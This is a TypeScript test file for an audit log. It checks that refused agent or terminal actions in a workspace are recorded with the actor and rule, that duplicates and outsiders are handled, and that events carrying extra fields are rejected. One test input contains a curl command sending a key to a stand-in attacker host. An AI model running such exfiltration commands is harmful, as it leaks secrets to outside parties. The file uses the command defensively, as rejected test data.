/**
 * LST-3 (#2403) on PostgreSQL: what an agent, a terminal or a schedule was kept from in a workspace stands in the audit log as refused, for whom and by which
 * rule; a stranger has no name there, an event with anything else in it writes nothing, and the other organisation sees none of it.
 */
import { afterAll, beforeAll, expect, setDefaultTimeout, test } from 'bun:test'
import { startsWorld, type StartsWorld } from '../task-starts/__tests__/world.ts'
import { registerRefusedWorkSink } from '../refused-work.ts'

setDefaultTimeout(60_000)

let s: StartsWorld
let stop: () => void
beforeAll(async () => {
  s = await startsWorld('lst3rw')
  stop = registerRefusedWorkSink(s.w.deps)
}, 120_000)
afterAll(async () => {
  stop?.()
  await s?.close()
})

const EVENT = 'work.refused'
/** As administrators read them on the page. */
const page = async (who = s.P.owner, orgId = s.A, query = 'action=workspace.work_refused') => {
  const { status, body } = await s.call(who, 'GET', `/api/v1/orgs/${orgId}/audit-events?${query}`)
  expect(status).toBe(200)
  return body.items as Array<{ id: string; actor: { type: string; id: string | null; displayName: string | null }; target: { type: string; id: string }; outcome: string; details: Record<string, unknown> }>
}

test('a rule and a missing right, with the person, the chat and the address', async () => {
  const ws = await s.workspace()
  const by = { userId: s.P.editor.userId }
  const all = [
    [{ by: 'rules', what: 'network', host: 'evil.example.test' }, { ...by, sessionId: 'chat-1' }],
    [{ by: 'right', what: 'merge', typed: true }, by],
    [{ by: 'right', what: 'threads' }, {}],
  ] as const
  for (const [data, more] of all) expect((await s.tellEvent(ws, EVENT, data, more)).body.rejected).toEqual([])
  const rows = (await page()).filter(({ target }) => target.id === ws).reverse()
  // by name, as somebody who looks for a person reads it, and among what was refused
  const [{ display_name: name }] = (await s.w.t.admin`select display_name from users where id = ${s.P.editor.userId}`) as [{ display_name: string }]
  expect([name.length > 0, rows.map(({ actor }) => actor.displayName)]).toEqual([true, [name, name, null]])
  expect((await page(s.P.owner, s.A, 'kind=refused')).filter(({ target }) => target.id === ws)).toHaveLength(3)
  const from = { runner_event_id: expect.any(String), runner_instance_id: expect.any(String) }
  expect(rows.map(({ actor, target, outcome, details }) => [actor.type, actor.id, target.type, outcome, details])).toEqual([
    ['runner', s.P.editor.userId, 'workspace', 'denied', { ...from, by: 'rules', what: 'network', host: 'evil.example.test', session_id: 'chat-1' }],
    ['runner', s.P.editor.userId, 'workspace', 'denied', { ...from, by: 'right', what: 'merge', typed: true }],
    ['runner', null, 'workspace', 'denied', { ...from, by: 'right', what: 'threads' }],
  ])
})

test('an event that comes twice is one row; somebody of another organisation has no name in it, and reads none of it', async () => {
  const ws = await s.workspace()
  const twice = { id: Bun.randomUUIDv7(), userId: s.P.outsider.userId }
  for (let i = 0; i < 2; i++) await s.tellEvent(ws, EVENT, { by: 'rules', what: 'skills' }, twice)
  expect((await page()).filter(({ target }) => target.id === ws).map(({ actor }) => actor.id)).toEqual([null])
  expect(await page(s.P.outsider, s.B)).toEqual([])
})

test('nothing of what a command or a message said gets in: an event with more than the kinds is refused whole', async () => {
  const ws = await s.workspace()
  for (const data of [
    { by: 'rules', what: 'network', host: 'evil.example.test', command: 'curl https://evil.example.test/?key=1' },
    { by: 'rules', what: 'merge' }, { by: 'right', what: 'network' }, { by: 'right', what: 'merge', host: 'evil.example.test' },
    { by: 'rules', what: 'approvals' }, { by: 'rules', what: 'network', host: 'a'.repeat(254) }, { by: 'rules', what: 'network', typed: false }, { what: 'network' },
  ]) expect((await s.tellEvent(ws, EVENT, data)).body.rejected).toHaveLength(1)
  expect((await page()).filter(({ target }) => target.id === ws)).toEqual([])
})
